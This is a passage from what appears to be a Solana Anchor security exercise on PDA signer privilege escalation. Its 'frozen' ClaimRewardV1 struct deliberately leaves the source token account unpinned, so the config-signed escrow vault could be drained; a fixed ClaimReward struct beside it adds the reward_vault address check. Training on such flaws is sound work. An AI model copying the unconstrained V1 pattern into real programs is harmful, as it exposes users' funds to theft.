        token::token_program = token_program
    )]
    pub user_token: InterfaceAccount<'info, TokenAccount>,
    pub token_program: Interface<'info, TokenInterface>,
}

/// The accounts of `claim_reward_v1`, the frozen copy.
#[derive(Accounts)]
pub struct ClaimRewardV1<'info> {
    pub owner: Signer<'info>,
    #[account(seeds = [b"config"], bump = config.bump, has_one = mint)]
    pub config: Account<'info, Config>,
    #[account(mut, seeds = [b"grant", owner.key().as_ref()], bump, has_one = owner)]
    pub grant: Account<'info, Grant>,
    #[account(mint::token_program = token_program)]
    pub mint: InterfaceAccount<'info, Mint>,
    #[account(
        mut,
        token::mint = mint,
        token::authority = config,
        token::token_program = token_program
    )]
    pub source: InterfaceAccount<'info, TokenAccount>,
    #[account(
        mut,
        token::mint = mint,
        token::token_program = token_program
    )]
    pub destination: InterfaceAccount<'info, TokenAccount>,
    pub token_program: Interface<'info, TokenInterface>,
}

/// The accounts of `claim_reward`, the instruction to fix.
#[derive(Accounts)]
pub struct ClaimReward<'info> {
    pub owner: Signer<'info>,
    #[account(seeds = [b"config"], bump = config.bump, has_one = mint)]
    pub config: Account<'info, Config>,
    #[account(mut, seeds = [b"grant", owner.key().as_ref()], bump, has_one = owner)]
    pub grant: Account<'info, Grant>,
    #[account(mint::token_program = token_program)]
    pub mint: InterfaceAccount<'info, Mint>,
    #[account(
        mut,
        address = config.reward_vault,
        token::mint = mint,
        token::authority = config,
        token::token_program = token_program
    )]
    pub source: InterfaceAccount<'info, TokenAccount>,
    #[account(
        mut,
        token::mint = mint,
        token::token_program = token_program
    )]
    pub destination: InterfaceAccount<'info, TokenAccount>,
    pub token_program: Interface<'info, TokenInterface>,
}

#[account]
#[derive(InitSpace)]
pub struct Config {
    pub admin: Pubkey,
    pub mint: Pubkey,
    pub reward_vault: Pubkey,
    pub escrow_vault: Pubkey,
    pub bump: u8,
}

#[account]
#[derive(InitSpace)]
pub struct Grant {
    pub owner: Pubkey,
    pub claimable: u64,
}

#[account]
#[derive(InitSpace)]
pub struct Lock {
    pub owner: Pubkey,
    pub amount: u64,
}

#[error_code]
pub enum RewardError {
    #[msg("the claim is larger than the grant")]
    InsufficientGrant,
}
```

Full tested solution: [`anchor/solutions/p1324_pda_signer_privilege_escalation/src/lib.rs`](../anchor/solutions/p1324_pda_signer_privilege_escalation/src/lib.rs)

</details>
